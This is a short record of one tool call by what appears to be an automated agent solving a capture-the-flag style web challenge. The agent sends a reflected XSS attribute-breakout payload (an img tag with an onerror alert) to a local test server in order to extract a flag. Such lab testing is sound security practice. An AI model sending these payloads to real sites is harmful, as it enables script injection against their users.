# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证img标签属性逃逸payload是否被正确解析并触发XSS执行","directly_call_identifier":"probe_img_tag_breakout_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","method":"GET","query-params":"name=x\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"apply_xss_bypass_payloads","op":"done"},{"content":"验证img标签属性逃逸payload是否在浏览器中实际执行JS并提取flag","id":"verify_img_breakout_execution","op":"add"}]}
```

